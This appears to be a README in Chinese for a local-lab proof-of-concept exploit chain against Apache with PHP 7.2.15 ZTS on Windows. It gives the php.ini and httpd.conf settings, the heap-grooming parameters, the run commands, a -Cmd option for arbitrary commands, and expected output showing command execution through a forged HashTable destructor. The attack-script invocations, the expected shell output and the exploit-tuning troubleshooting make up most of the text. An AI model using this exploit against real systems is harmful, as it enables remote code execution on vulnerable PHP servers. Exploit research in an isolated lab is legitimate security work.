# PoC 脚本说明

所有脚本都是本地实验工具，目标为 `127.0.0.1:8080` 上的 Apache + PHP 7.2.15 x86 ZTS。
运行前先把脚本顶部的 `$Root` 改成你自己的实验目录（当前保留原实验机路径
`C:\Users\eq59\...\t238\replica`）。

## 文件与校验值

| 文件 | 作用 | SHA256 |
|---|---|---|
| `s3g.ps1` | 最终利用驱动：producer + consumer + 结果检查 | `BAF58AE63A6F1CD725F3DBD62EFA23C276CEC0E4D59C2FA7CBA9FEBC66CDA929` |
| `s3g.pre.ps1` | 改动前的基线驱动（`val=0x41414141`，无伪造 HashTable） | `9DB4786E3CD641D442A174D60F54E1B99D3A1B4952F8BF656646E44C7B8DCE85` |
| `s3g.diff.txt` | `s3g.pre.ps1 -> s3g.ps1` 的 135 行 diff | `5056B4C98C8ECEAEC926B026A520BAF516D5EA28FB5D598E4509CC56EB07CB20` |
| `s3a_prod.ps1` | 只发 producer，用于校准 OOM 窗口 | `414B7063013437E2516EF3E6CD3D24CBD5E3C0EF490C73D5B94A0978D3A66E78` |
| `dbg13.py` | WoW64 调试器：解析 `main_chunk`、`E8`、`php7ts` base、`E8mem`、页表 | `E5EC4250CB4949F5595E459FAAC87DA69C91BC91A106F4232B2D45333A28C9C8` |
| `client.ps1` | chunked HTTP 客户端，发送 consumer body | `3F690D6B4C2A8668B0586056963D9711F372F50AFAE009D85B6FA1DA2E33D9BF` |
| `restart_apache2.ps1` | 重启 httpd（无 CIM），打印 `PARENT=/CHILD=` | `B47B1C5737F5DF69044CE74F535444CE93356CD638EC50E391F924B8A1787253` |
| `verify_layout.ps1` | 离线校验 175 B 载荷的每个字段（不发请求） | `6D4A1D6FB8E3E4F8BF67469C3E973C300424749C97878E265EEAFCF15A4F77D3` |

`s3g.ps1` 每次运行都会重新生成 `*.carrier.bin` / `*.body.bin`；这些是按运行地址变化的中间产物，
不要提交。仓库中的 `evidence/carrier-175B.bin` 是按 `chunk=0x04000000` 生成的静态样本。

## 依赖

- Windows x64（WoW64 运行 32 位 Apache/PHP）；
- PowerShell 7（`pwsh`）；
- Python 3（`py -3`），`dbg13.py` 只用标准库 `ctypes`；
- 运行 `ROLLBACK.sh` 需要 bash（Git Bash / WSL 均可）。

## 实验配置要点

`php.ini`：

```ini
memory_limit = 4M
session.upload_progress.enabled = On
session.upload_progress.cleanup = On
session.upload_progress.name = PHP_SESSION_UPLOAD_PROGRESS
session.name = AAAAA...（8000 个 A）
```

`httpd.conf`（实验根目录下的那份）：

```apache
Listen 127.0.0.1:8080
ThreadsPerChild 1
LoadFile "...\php\php7ts.dll"
LoadModule php7_module "...\php\php7apache2_4.dll"
PHPIniDir "...\php"
AddType application/x-httpd-php .php
<Directory "...\htdocs\cons">
    php_value memory_limit 8M
</Directory>
```

`htdocs/cons/trig.php` 只需一行 `<?php session_start();`。

## 运行顺序

```powershell
# 1. 重启，拿到 worker PID
pwsh -NoProfile -File .\restart_apache2.ps1

# 2. 离线确认载荷字段
pwsh -NoProfile -File .\verify_layout.ps1

# 3. 发利用（约 40 s，期间调试器附着 worker）
pwsh -NoProfile -File .\s3g.ps1 -Out s3g -N 4000 -VLen 175 -DbgSecs 40

# 4. 取结果
Get-Content ..\replica\t
```

换命令：

```powershell
pwsh -NoProfile -File .\s3g.ps1 -Out s3g4 -N 4000 -VLen 175 -DbgSecs 35 -Cmd 'cmd /c ver>..\v'
```

`-Cmd` 最长 23 字节（UTF-8/ASCII 计），超过脚本直接 `CMD_TOO_LONG` 退出。

## 期望输出

```text
LAYOUT chunk=0x04000000 E8=0x040969A8 S=0x04096910 ZIF=0x72D19050 cmdLen=18
E8mem=010000000a000000106909040000000007140000000000000100000006000000
PANIC#1 ret=php7ts+0x11286
=== SHELL MARKER ...\replica\t ===
desktop-0nca0io\eq59
```

- 命令在 `popen` 中同步执行完并把输出写盘，随后 `zend_array_destroy` 释放内部指针触发
  `zend_mm_heap corrupted`，worker 以 exit 1 结束；Apache 父进程会自动拉起新 worker。
- 一次请求只执行一条命令；不要把多条命令拼进 `-Cmd`。

## 故障排查

- `PARSE_FAIL`：调试器没抓到 `main_chunk` / `base`。把 `-DbgSecs` 加大，确认
  `dbg13.py` 能附着到 `restart_apache2.ps1` 打印的 `CHILD`。
- `NO_MARKER`：检查 `E8mem` 是否以 `010000000a` 开头、`E8map page=150 ... bin=13`；
  不是则说明 192 B bin 没回收目标页，先确认 `-N 4000 -VLen 175` 与 1001 个 filler 未变。
- worker 没崩但也没输出：确认 `pDestructor` 等于 `php7ts base + 0x1C9050`，且
  `php7ts.dll` 的基址是从日志解析的而不是写死。
